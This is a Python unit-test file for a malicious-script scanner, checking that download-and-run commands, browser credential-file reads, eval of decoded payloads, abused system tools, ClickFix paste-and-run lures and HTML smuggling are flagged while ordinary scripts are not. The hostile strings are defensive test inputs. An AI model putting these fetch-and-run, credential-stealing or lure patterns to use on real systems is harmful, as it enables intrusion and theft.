# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Script, command and web rules that called ordinary files and commands something they are not, each with the pattern
the rule exists for next to it. Everything is text rated in memory; nothing is run or written, and the addresses are
documentation addresses. Telling words are put together from pieces."""
import base64
import os
import random
import re
import struct
import time
import unittest
import zlib

from tests import _env  # noqa: F401
import engine as E
import selftest  # noqa: F401  (its page is rated by tests/test_false_positives.py)
import syscheck as S
from tests.test_commands import finding, rate
from tests.test_deep_script_rules import lnk, reasons, script

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
FETCH_RUN, HIDDEN, TOOLS, LOGINS, LURE = (E.SCRIPT_RULES[i][1] for i in (0, 1, 5, 6, 12))
BLOCK, SMUGGLED = 'large hidden base64 block', 'HTML smuggling'
WEB = 'https://files.example.com/'
IWR, PSH, MSH, START = 'Invoke-Web' 'Request', 'power' 'shell', 'msh' 'ta', 'Start-' 'Process'
LOGIN, UNPROTECT, W32 = 'Login ' 'Data', 'Crypt' 'UnprotectData', 'win32' 'crypt'
ATOB, B64D = 'at' 'ob', 'b64' 'decode'


class Rated(unittest.TestCase):
    def low(self, text, *names, why=None):
        for name in names:
            r = script(text, name)
            self.assertEqual(r['level'], 'low', (name, text[:300], r['reasons']))
            if why:
                self.assertFalse([x for x in reasons(r) if why in x], (name, text[:300]))

    def hit(self, text, why, *names):
        for name in names:
            got = reasons(script(text, name))
            self.assertTrue([x for x in got if why in x], (name, text[:300], got))


class NamesThatEndLikeATool(Rated):
    def test_a_variable_named_doc_url(self):
        for var in ('$docUrl', '$script:FeedsDocUrl', '$my_curl', '$forwget'):
            self.low(f"{var} = '{WEB}tool-setup.exe'\nWrite-Host \"See {var}\"\n{START} notepad.exe\n", 'a.ps1', why=FETCH_RUN)
        self.low(f"const docUrl = '{WEB}tool-setup.exe';\nfunction go(x) {{ return /a/.exec(x) }}\n", 'a.js', why=FETCH_RUN)

    def test_the_tool_itself(self):
        for line in (f'curl -o t.exe {WEB}t.exe', f'curl.exe -o t.exe {WEB}t.exe', f'@curl -o t.exe {WEB}t.exe',
                     f'wget {WEB}t.exe', f'$curl = "curl.exe"\n& $curl {WEB}t.exe -o t.exe'):
            self.hit(line + f'\n{START} t.exe\n', FETCH_RUN, 'a.ps1')
        self.hit(f'x=1;curl -s {WEB}i | sh', FETCH_RUN, 'a.bat')


class OnlyDownloaded(Rated):
    """A program that is downloaded and not started."""
    ONLY = (f'curl.exe -L -o jq.exe {WEB}jq.exe', f'curl -o jq.exe {WEB}jq.exe', f'{IWR} -Uri {WEB}jq.exe -OutFile jq.exe',
            f'{IWR} "{WEB}jq.exe" -OutFile "C:\\Tools\\jq.exe"', f'wget {WEB}jq.exe -O jq.exe')

    def test_commands(self):
        for cmd in self.ONLY:
            for x in (cmd, f'{PSH}.exe -NoProfile -Command "{cmd}"', f'cmd.exe /c {cmd}', f'cmd /c "{cmd}"'):
                self.assertNotIn(FETCH_RUN, reasons(rate(x)), x)
                self.assertIsNone(finding(x), x)

    def test_scripts(self):
        for line in self.ONLY:
            self.low(line + '\n', 'a.ps1', 'a.bat', why=FETCH_RUN)
        two = f'curl.exe -L -o a.exe {WEB}a.exe\r\ncurl.exe -L -o b.exe {WEB}b.exe\r\ncertutil.exe -hashfile b.exe SHA256\r\n'
        self.low(two, 'a.bat', why=FETCH_RUN)
        self.low(f'{PSH}.exe -Command "{IWR} {WEB}a.exe -OutFile a.exe"\r\n' * 2, 'a.bat', why=FETCH_RUN)
        self.low(f'import requests\nurls = [\n  "{WEB}a.exe",\n  "{WEB}b.exe",\n]\nnames = {{\n  "a.exe": 1,\n  "b.exe": 2}}\n'
                 'for u in urls:\n    open(u[-5:], "wb").write(requests.get(u).content)\n', 'a.py', why=FETCH_RUN)
        self.low(f'{IWR} `\n  -Uri "{WEB}a.exe" `\n  -OutFile "a.exe"\n# a.exe is saved here\n', 'a.ps1', why=FETCH_RUN)

    def test_started_afterwards(self):
        get, bat = f'{IWR} {WEB}t.exe -OutFile t.exe', f'curl -o t.exe {WEB}t.exe'
        for run in ('.\\t.exe', '& .\\t.exe', '& "$env:TEMP\\t.exe"', '& $out', '&"$out"', '. .\\t.exe', '"C:\\Tools\\t.exe" /S', 't.exe /S',
                    'cmd /c t.exe', 'cmd.exe /c "t.exe"', 'cmd /c start t.exe', 'start t.exe', f'{START} $out',
                    '[Diagnostics.Process]::Start($out)', '$x = & $out', 'Invoke-Item $out', 'saps $out', 'explorer t.exe', 'if ($ok) { .\\t.exe }', 'if ($ok) { & ".\\t.exe" }', 'start $out', '$p.StartInfo.FileName = $out; $p.Start()',
                    '$a = New-ScheduledTaskAction -Execute t.exe', 'schtasks /create /tn T /tr t.exe /sc onlogon'):
            self.hit(f'{get}\n{run}\n', FETCH_RUN, 'a.ps1')
            self.hit(f'{get}; {run}', FETCH_RUN, 'a.ps1')
        for run in ('t.exe', '"%TEMP%\\t.exe"', '%TEMP%\\t.exe /q', 'start "" "C:\\Program Files\\t.exe"', 'start /wait t.exe', 'call t.exe',
                    'start "" /b /min "%TEMP%\\t.exe"', 'msiexec /i t.msi', 'if exist t.exe start t.exe', 'if exist t.exe t.exe', 'if exist t.exe ( t.exe )',
                    '@t.exe', 'if errorlevel 1 (echo x) else t.exe',
                    'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v T /d %CD%\\t.exe'):
            self.hit(f'{bat}\r\n{run}\r\n', FETCH_RUN, 'a.bat')
            self.hit(f'{bat} && {run}', FETCH_RUN, 'a.bat')
            self.assertIsNotNone(finding(f'cmd.exe /c "{bat} && {run}"'), run)
        self.assertIsNotNone(finding(f'{PSH}.exe -c "{get}; .\\t.exe"'))
        self.assertIsNotNone(finding(f'{PSH}.exe -c "{get}; & (Join-Path $env:TEMP t.exe)"'))

    def test_started_in_other_ways(self):
        for run in ('& (Join-Path $env:TEMP "t.exe")', '&(".\\t.exe")', '. ("$env:TEMP\\t.exe")', '(& .\\t.exe)', '[void](& ".\\t.exe")',
                    '$r = .\\t.exe', '& "$env:TEMP\\curl.exe"', 'pcalua -a t.exe'):
            self.hit(f'{IWR} {WEB}t.exe -OutFile t.exe\n{run}\n', FETCH_RUN, 'a.ps1')
        for run in ('(t.exe)', '(\r\nt.exe\r\n)', '(start t.exe)', 'start "" /D "C:\\a b" t.exe', 'start "" /d %TEMP% t.exe', 'start /affinity 1 t.exe',
                    'for %%a in (1) do @t.exe', 'if not errorlevel 1 t.exe', 'if defined x t.exe', 'if "%x%"=="1" "t.exe"', 'if %x% equ 1 (t.exe)',
                    'if exist "C:\\a b\\t.exe" "C:\\a b\\t.exe"', f'{PSH} .\\t.exe', f'{PSH} -NoP -W Hidden -Command "& \'t.exe\'"',
                    '%TEMP%\\certutil.exe'):
            self.hit(f'curl -o t.exe {WEB}t.exe\r\n{run}\r\n', FETCH_RUN, 'a.bat')
        for run in ('Popen(["t.exe"])', 'startfile("t.exe")', 'system("t.exe")', 'call(["t.exe"])', 'ctypes.windll.kernel32.WinExec(b"t.exe", 0)'):
            self.hit(f'open("t.exe", "wb").write(requests.get("{WEB}t.exe").content)\n{run}\n', FETCH_RUN, 'a.py')
        self.hit(f'x = "{IWR} {WEB}t.exe"\nShell Environ("TEMP") & "\\t.exe", vbHide\n', FETCH_RUN, 'a.vbs')

    def test_other_things_done_with_the_file(self):
        for use in ('Copy-Item t.exe C:\\Tools', '$h = (Get-FileHash "t.exe").Hash', 'if (Test-Path t.exe) { "ok" }', 'Write-Host "Saved t.exe"',
                    'Remove-Item (Join-Path $d "t.exe")', '$m = @{\n "t.exe" = 1\n}'):
            self.low(f'{IWR} {WEB}t.exe -OutFile t.exe\n{use}\n', 'a.ps1', why=FETCH_RUN)
        for use in ('if exist t.exe echo ok', 'if not exist t.exe exit /b 1', 'copy t.exe C:\\Tools', 'if errorlevel 1 echo no t.exe', '(echo t.exe)'):
            self.low(f'curl -o t.exe {WEB}t.exe\r\n{use}\r\n', 'a.bat', why=FETCH_RUN)
        self.low(f'open("t.exe", "wb").write(requests.get("{WEB}t.exe").content)\nprint(platform.system(), "t.exe")\n', 'a.py', why=FETCH_RUN)
        self.hit(f'u = "{WEB}t.exe"\nCreateObject("MSXML2.X' f'MLHTTP").Open "GET", u\nCreateObject("WScript.Shell").Exec "t.exe"\n', FETCH_RUN, 'a.vbs')
        for run in ('os.startfile("t.exe")', 'subprocess.run(["t.exe"])', 'os.system("t.exe")', 'os.popen("t.exe")'):
            self.hit(f'urllib.request.urlretrieve("{WEB}t.exe", "t.exe")\n{run}\n', FETCH_RUN, 'a.py')
        self.hit(f"const u = '{WEB}t.exe';\nexecSync(`curl -o t.exe ${{u}}`);\nspawn('t.exe');\n", FETCH_RUN, 'a.js')


class SignInWords(Rated):
    def test_the_two_words_in_ordinary_text(self):
        for text, names in (('# validate login data\nx = 1\n', ('a.py', 'a.ps1')), ('#login data\n//login data\n', ('a.py', 'a.js')),
                            ("Write-Host 'Reading login data from the CSV'\n", ('a.ps1',)),
                            ("alert('Please check your login data and try again.')", ('a.js', 'a.html')),
                            ('<p>Your login data is stored safely</p><p>E-mail/login data</p>', ('a.html',)),
                            ('log("Login data saved"); warn("empty oauth login data"); t("login data, please")', ('a.js', 'a.html')),
                            ('t = {a: "Login data", b: "User data"}; window.appData = {}', ('a.js', 'a.html')),
                            ('# checks user/login data\nx = 1\n', ('a.py', 'a.ps1')), ('<h1>Registration/login data\n</h1>', ('a.html',)),
                            ('const de = {title: "Login data", note: "\\nLogin data"}; <legend title="Login data">', ('a.js', 'a.html'))):
            self.low(text, *names, why=LOGINS)

    def test_the_browsers_file(self):
        low = LOGIN.lower()
        for text in (f'copy "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\{LOGIN}" x', f'p = base + "/Default/{LOGIN}"',
                     f"open(f'{{d}}//{LOGIN}')", f'p = f"{{d}}\\\\{LOGIN} For Account"', f'cp ~/.config/x/Default/{low}\n',
                     f'p = os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "{LOGIN}")',
                     f"names = '{LOGIN}|Web Data|Cookies'.split('|')", f'$n = "{LOGIN}"\n$d = "$env:APPDATA\\Opera"',
                     f'cd $env:USERPROFILE; dir -r "{LOGIN}"', f'for f in os.walk(os.path.expanduser("~")): "{LOGIN}" in f',
                     f'const f = "{LOGIN}"; new sqlite3.Database(tmp)', f'Get-ChildItem $env:LOCALAPPDATA -Filter "{LOGIN}*" -Recurse',
                     "p = r.getenv('LOCALAPPDATA') + '\\\\Login' + ' Data'"):
            self.hit(text, LOGINS, 'a.py', 'a.ps1', 'a.js')
        self.assertIsNotNone(finding(f'cmd.exe /c copy "C:\\Users\\me\\AppData\\Local\\x\\{LOGIN}" C:\\x'))

    def test_a_program_that_decrypts_its_own_settings(self):
        own = f'def _dpapi(name, data):\n    fn = ctypes.windll.crypt32.{UNPROTECT}\n    return fn(data)\nsettings = _dpapi("key", blob)\n'
        self.low(own, 'a.py', 'a.ps1', why=LOGINS)
        self.low(f'import {W32}\ncookies = {W32}.{UNPROTECT}(saved)[1]\n', 'a.py', why=LOGINS)
        for name in ('seal.py', 'streak.py'):               # Ellis's own files that keep a key this way
            with open(os.path.join(ROOT, name), encoding='utf-8') as f:
                self.low(f.read(), name, why=LOGINS)

    def test_a_program_that_decrypts_a_browsers_key(self):
        for more in ('p = "Google\\\\Chrome"', 'k = s["os_crypt"]["encrypted_key"]', 'd = appdata + "/discord"', 'x = "Network/Cookies"',
                     'for b in ("Brave", "Edge"): pass'):
            self.hit(f'{more}\nv = {W32}.{UNPROTECT}(b)\n', LOGINS, 'a.py')
            self.hit(f'v = {W32}.{UNPROTECT}(b)\n{more}\n', LOGINS, 'a.py')


class DecodedText(Rated):
    def test_a_search_next_to_a_decode(self):
        for text in (f'function f(u){{var a=u.split(","),m=/:(.*?);/.exec(a[0])[1],r={ATOB}(a[1]);return new File([r],"x",{{type:m}})}}',
                     f'var r={ATOB}(a[1]),m=/:(.*?);/.exec(a[0])[1];', f'const n=re.exec(a[0])?.[1],b={ATOB}(a[1]);',
                     f'const s = {ATOB}(p);\nconst m = /exp=(\\d+)/.exec(s);', f'const m = /exp=(\\d+)/.exec({ATOB}(p));'):
            self.low(text, 'a.js', 'a.html', why=HIDDEN)

    def test_decoded_text_that_is_run(self):
        node = "const cp = require('child_" "process');\n"
        for text in (f'eval({ATOB}(p))', f'new Function({ATOB}(p))()', f'window.eval({ATOB}(p))', f'var s = {ATOB}(p); eval(s)',
                     f"{node}cp.exec({ATOB}(p));", f"{node}cp.exec(Buffer.from(p, 'base64').toString());", f'{node}const s = {ATOB}(p);\ncp.exec(s);',
                     f"require('child_" f"process').exec({ATOB}(p))", f"const sh = require('shelljs');\nsh.exec({ATOB}(p))"):
            self.hit(text, HIDDEN, 'a.js')
        for text in (f'exec(base64.{B64D}(p))', f'import builtins\nbuiltins.exec(base64.{B64D}(p))', f's = base64.{B64D}(p)\nexec(s)'):
            self.hit(text, HIDDEN, 'a.py')


class ToolsWithAnEverydayUse(Rated):
    def test_ordinary_scripts(self):
        self.low(f'curl -L -o deps.zip {WEB}deps.zip\ntar -xf deps.zip\nmsbuild src\\App.csproj /p:Configuration=Release\n'
                 'Start-Process bin\\App.exe\n', 'a.ps1', 'a.bat', why=TOOLS)
        self.low('schtasks /create /tn "Log clean-up" /tr "%~f0" /sc daily /f\r\n'
                 'forfiles /p "%TEMP%\\logs" /m *.log /d -30 /c "cmd /c del @path"\r\n', 'a.bat', why=TOOLS)
        self.low('InstallUtil.exe /u bin\\Service.exe\r\nsc create Service binPath= "C:\\Service\\Service.exe"\r\n', 'a.bat', 'a.ps1', why=TOOLS)
        self.low('odbcconf /a {CONFIGSYSDSN "SQL Server" "DSN=Sales|Server=db01"}\r\nschtasks /create /tn T /tr t.bat\r\n', 'a.bat', why=TOOLS)
        self.assertEqual(script('msbuild App.csproj', 'a.ps1')['score'], E.TOOLS_EVERYDAY[0])

    def test_the_trick(self):
        for line in ('msbuild %TEMP%\\x.csproj', 'msbuild.exe C:\\Users\\Public\\x.xml', 'msbuild "$env:TEMP\\x.csproj"', 'msbuild C:\\ProgramData\\x.xml',
                     'installutil /logfile= /logtoconsole=false /u C:\\x\\a.dll', 'installutil /u %APPDATA%\\a.dll',
                     'installutil C:\\Users\\Public\\a.dll /u', 'odbcconf /a {REG' 'SVR C:\\x\\a.dll}',
                     f'forfiles /p C:\\ /m a.txt /c "{PSH} -File x.ps1"', 'forfiles /m a.txt /c "%TEMP%\\a.exe"',
                     'forfiles /p C:\\Windows\\System32 /m notepad.exe /c "C:\\x\\a.exe"'):
            self.assertEqual({t: p for p, t, h in script(line, 'a.bat')['reasons']}.get(TOOLS), 15, line)

    def test_running_commands_shortcuts_and_macros_count_as_before(self):
        for cmd in ('msbuild C:\\src\\App.csproj', 'forfiles /p C:\\logs /c "cmd /c del @path"', 'installutil /u a.dll',
                    'odbcconf /a {CONFIGDSN x}', '"C:\\Tools\\MSBuild.exe" App.csproj'):
            self.assertEqual(sum(p for p, t, h in rate(cmd)['reasons']), 15, cmd)
            self.assertIn(TOOLS, reasons(rate(cmd)), cmd)
            r = E.new_result('a.lnk')
            E.analyze_lnk(r, lnk(cmd))
            self.assertEqual({t: p for p, t, h in r['reasons']}.get('shortcut: ' + TOOLS), 15, cmd)


class HelpAndLures(Rated):
    TEXTS = ('Press Win+R, type %appdata% and press Enter. Drop the mod into the folder that opens.',
             'Press Win + R, type winver and press Enter.', 'Press Windows key + R, type cmd, click OK and fix the path.',
             'Win+Right: next window. Win+Up: center it. Alt+Enter: properties.', 'Press Ctrl+V to paste it. Verify the total.',
             'To copy a cell press Ctrl+C, then press Ctrl+V and Enter.', 'Win + R: open Run. Win + V: clipboard history, paste from it.',
             'Win + R opens Run. Dates are shown in human-readable form.', 'Press Win+R to open the human resources folder.',
             'Install it, run command "Paste Image" and press Ctrl+V.',
             'Ctrl+V  Paste   Win+R  Run   Win+X  Quick menu   Alt+Enter  Properties')
    LURES = ('To prove you are human: press Win+R, then press Ctrl+V and press Enter.', 'Press Windows Key + R. Paste the code. Press Enter.',
             '1. Windows + R 2. CTRL + V 3. Enter', 'Hold the Windows logo key + R, then paste it in the box and press OK.',
             'Press Win+X, open the menu, press Ctrl+V, then Enter.', 'Open PowerShell as administrator, press Ctrl+V and press Enter to fix it.',
             'I am not a robot. Press Ctrl+V to complete the captcha.', 'Press Win + R to complete the captcha.',
             'Press Windows + R, Ctrl + V, then OK.', 'Verification steps: 1. Windows Button + R 2. Press CTRL + V 3. Press Enter',
             'Press Win+R, right-click and select "Paste", then click OK.')

    def test_ordinary_help(self):
        for text in self.TEXTS:
            self.low(text, 'README.txt', 'README.md', why='ClickFix')
            self.low(f'<html><body><p>{text}</p></body></html>', 'help.html', why='ClickFix')
            self.low(f'@echo off\r\necho {text}\r\n', 'fix.bat', why='ClickFix')
            keys = re.sub(r'\b(Win(?:dows)?|Ctrl|Alt|Enter|R|V|X|Right|Up|C)\b', r'<kbd>\1</kbd>', text)
            self.low(f'<html><body><ul><li>{keys}</li></ul></body></html>', 'help.html', why='ClickFix')

    def test_lures(self):
        for text in self.LURES:
            self.hit(text, 'ClickFix', 'a.txt', 'a.md', 'a.html', 'a.js')

    def test_lures_with_the_keys_in_tags(self):
        for text in self.LURES:
            bold = re.sub(r'\b(Windows(?: logo)?(?: Key)?|Win|Ctrl|CTRL|R|V|X)\b', r'<b>\1</b>', text)
            for page in (bold, text.replace(' ', '&nbsp;'), bold.replace('+', '&#43;'), bold.replace('+', '<!-- x -->&#8203;+')):
                self.hit(f'<html><body><p>{page}</p></body></html>', 'ClickFix', 'a.html')
        page = ('<li>Press <b>Windows Key</b> + <b>R</b></li><li>Press <b>Ctrl</b> + <b>V</b></li><li>Press Enter</li><script>'
                'function c(){t.select();document.exec' 'Command("copy")}</script>')
        r = script(page, 'a.html')
        self.assertIn((35, LURE), [(p, t) for p, t, h in r['reasons']])
        self.assertNotEqual(r['level'], 'low')

    def test_copy_buttons(self):
        clip = 'navigator.clip' 'board.writeText'
        self.low(f'<button onclick="{clip}(code)">Copy</button><p>Please confirm your order. The girl curled up.</p>', 'a.html', why='ClickFix')
        self.low('<script>function c(){document.exec' f'Command("copy")}}</script><p>{PSH} and cmd are shells.</p>'
                 f'<script>hl = ["bash", "{PSH}"]</script>', 'a.html', why='ClickFix')
        old = '<script>function c(){document.exec' 'Command("copy")}</script>'
        self.low(f'{old}<pre><code class="{PSH} hljs">Get-Item</code></pre><i title="Cmd + C">x</i>', 'a.html', why='ClickFix')
        # a shell named far away in the page is no nearer because the tags between are not shown
        self.low(f'<script>{clip}(x)</script>' + '<p class="abcdefghijklmnopqrstuvwxyz">word</p>' * 60 + PSH, 'a.html', why='ClickFix')
        self.hit(f'{old}<textarea id="t">{PSH} -c x</textarea>', 'ClickFix', 'a.html')
        for cmd in (f'{PSH} -c x', f'{MSH} {WEB}a', 'cmd /c x'):
            self.hit(f'<script>{clip}("{cmd}")</script>', 'ClickFix', 'a.html')
            self.hit(f'<script>t.value = "{cmd}"; t.select(); document.exec' 'Command("copy")</script>', 'ClickFix', 'a.html')
        self.hit(f'<script>{clip}("irm {WEB}a")</script>', 'ClickFix', 'a.html')

    def test_the_projects_own_documents(self):
        for name in ('README.md', 'PRIVACY.md', 'DETECTIONS.md', 'SECURITY.md'):
            with open(os.path.join(ROOT, name), encoding='utf-8') as f:
                self.low(f.read(), name, 'x.txt')


def png(size):
    """A picture of random dots, as a real encoder writes it."""
    def chunk(kind, data):
        return struct.pack('>I', len(data)) + kind + data + struct.pack('>I', zlib.crc32(kind + data))
    rows = b''.join(b'\0' + random.Random(i).randbytes(900) for i in range(size // 901 + 1))
    return (b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', struct.pack('>IIBBBBB', 300, len(rows) // 901, 8, 2, 0, 0, 0))
            + chunk(b'IDAT', zlib.compress(rows)) + chunk(b'IEND', b''))


class ReportsWithPictures(Rated):
    PIC = 'data:image/png;base64,' + base64.b64encode(png(60000)).decode()
    RAW = base64.b64encode(random.Random(5).randbytes(60000)).decode()
    EXPORT = ('<button onclick="save()">Save as CSV</button><script>function save(){const b=new Blob([rows.join("\\n")],{type:"text/csv"});'
              'const a=document.createElement("a");a.href=URL.createObjectURL(b);a.download="table.csv";a.click()}</script>')

    def test_a_picture_and_an_export_button(self):
        for show in (f'<img src="{self.PIC}">', f"<img alt='x' src='{self.PIC}'>", f'<img src={self.PIC}>',
                     f'<div style="background:url({self.PIC})"></div>', f'<div style="background:url(&quot;{self.PIC}&quot;)"></div>',
                     f'<style>@font-face{{src:url("data:font/woff2;base64,d09GMgABAAAAA{self.RAW}")}}</style>',
                     f'<a href="{self.PIC}" class="lightbox">x</a>', f'<svg><image xlink:href="{self.PIC}"/></svg>',
                     f'<img src="{self.PIC}"><script>l.href = img.src; l.download = "chart.png"</script>',
                     f'<link rel="icon" href="{self.PIC}">', f'<a download="chart.png" href="{self.PIC}">Chart</a>'):
            for more in (self.EXPORT, '<a download="table.csv" href="table.csv">Table</a>'):
                r = script(f'<!doctype html><html><head></head><body>{show}{more}</body></html>', 'report.html')
                self.assertEqual(r['score'], 0, (show[:60], r['reasons']))

    def test_hidden_files_still_count(self):
        raw, fake = self.RAW, self.PIC + self.RAW
        read = f'<script>x = {ATOB}(document.images[0].src.split(",")[1]); a.href = URL.createObjectURL(new Blob([x])); a.download = "a.zip"</script>'
        for page in (f'<script>var d = "{raw}";</script>' + self.EXPORT, f'<script>var src = "{self.PIC}";</script>' + self.EXPORT,
                     f'<div id="d">{raw}</div>' + self.EXPORT, f'<img src="data:image/png;base64,{raw}">' + self.EXPORT,
                     f'<img src="data:image/svg+xml;base64,{raw}">' + self.EXPORT, f'<a download="a.zip" href="data:application/zip;base64,{raw}">x</a>',
                     f'<a download="a.zip" href="{fake}">x</a>', f'<a href="{fake}" download="a.exe">x</a>',
                     f'<img src="{fake}">' + read,
                     f'<img src="{fake}"><script>fetch(document.images[0].src).then(go); a.download = "a.zip"</script>',
                     f'<img src="{fake}"><script>s = e.getAttribute("src"); y = {ATOB}(s); a.download = "a.zip"</script>',
                     f'<img src="{fake}"><script>y = {ATOB}(e["src"].slice(22)); a.download = "a.zip"</script>',
                     f'<img src="{fake}"><script>fetch(e["src"]).then(go); a.download = "a.zip"</script>',
                     f'<a download="a.&#101;xe" href="{fake}">x</a>', f'<a download="a.exe" title="{"x " * 600}" href="{fake}">x</a>', f'<a id="x" href="{fake}"></a><script>x.download = "a.zip"; x.click()</script>',
                     f'<img src="{fake}"><script>l.href = document.images[0].src; l.download = "a.zip"</script>',
                     f'<img src="{fake}"><script>l.download = "a.zip"; l.href = document.images[0].src</script>',
                     f'<img src="{fake}"><script>r.open("GET", document.images[0].src); l.download = "a.zip"</script>',
                     f'<div id="d"> src="{fake}"</div><script>y = {ATOB}(d.textContent.slice(9)); l.download = "a.zip"</script>',
                     f'<img src="{self.PIC}"><script>d = "{raw}"</script>' + self.EXPORT):
            r = script(f'<!doctype html><html><body>{page}</body></html>', 'a.html')
            got = reasons(r)
            self.assertTrue(any(SMUGGLED in x for x in got) and any(BLOCK in x for x in got), (page[:80], got))
            self.assertGreaterEqual(r['score'], 47)

    def test_quick(self):
        for text in ('<', '<a ', ' src="data:image/png;base64,iVBORw0KGgo', 'url(data:font/a;base64,/9j/', '<script', '<script></script', '&nbsp;',
                     '&#', ' src=', 'data:image/', ' href="data:image/png;base64,/9j/" download="a.', 'a' * 50, ' ' * 50, f'.src {ATOB} '):
            t = time.perf_counter()
            page = (text * (400000 // len(text))).lower()
            E.shown_text(E.without_pictures(page + ';base64,'))
            self.assertLess(time.perf_counter() - t, 3, text)


class Quick(unittest.TestCase):
    def test_changed_patterns_take_time_in_step_with_the_text(self):
        pats = []

        def walk(rx):
            if isinstance(rx, tuple):
                for x in rx:
                    walk(x)
            else:
                pats.extend([p.pattern for p in rx.plain] if isinstance(rx, E.Near) else [rx])
        for i in (0, 1, 5, 6, 12):
            walk(E.SCRIPT_RULES[i][2])
        walk(E.TOOLS_EVERYDAY[2])
        walk(E._READ_BACK)
        pats += [E._SAVED_AS.pattern, E._SAVES_AS]
        parts = ['a', ' ', '\n', '(', '[', '{', '"', "'", '\\', '&', ';', '%temp%\\', '.exe ', '& "', '\n"a', 'start ', 'start "a" ', 'cmd.exe ',
                 '/c ', PSH + '.exe ', 'a = ' + ATOB + '(', 'x=', '.exec(', 'exist a ', 'exist ', '//login data', '"' + LOGIN.lower(), 'ctrl+v ', 'press ctrl+v ', 'win+r ',
                 'win ', 'paste ', 'click paste', 'forfiles ', 'installutil ', 'forfiles /m ', '\\temp\\', 'run ', 'buffer.from(', '.src =', '$env:temp',
                 '&(', '\n(', '$a = .\\', 'exist "a" ', '==a ', 'start /d a ', PSH + ' -a hidden ', 'shell a ', '<textarea', '.href=a.src ', '.download="a']
        for p in dict.fromkeys(pats):
            rx = re.compile('(?=(' + p + '))')          # as Near asks: every place, not only the first
            for part in parts:
                text = part * (25000 // len(part)) + ' ' * 25000
                t = time.perf_counter()
                n = sum(1 for _ in rx.finditer(text))
                self.assertLess(time.perf_counter() - t, 2, (p[:80], part, n))


class SameAnswerElsewhere(unittest.TestCase):
    def test_run_box_and_task_checks(self):
        self.assertEqual(S.runbox_risk(f'{PSH} -c "{IWR} {WEB}t.exe -OutFile t.exe; .\\t.exe"')[0], 'critical')
        self.assertIsNone(finding('msbuild C:\\src\\App.csproj'))


if __name__ == '__main__':
    unittest.main()
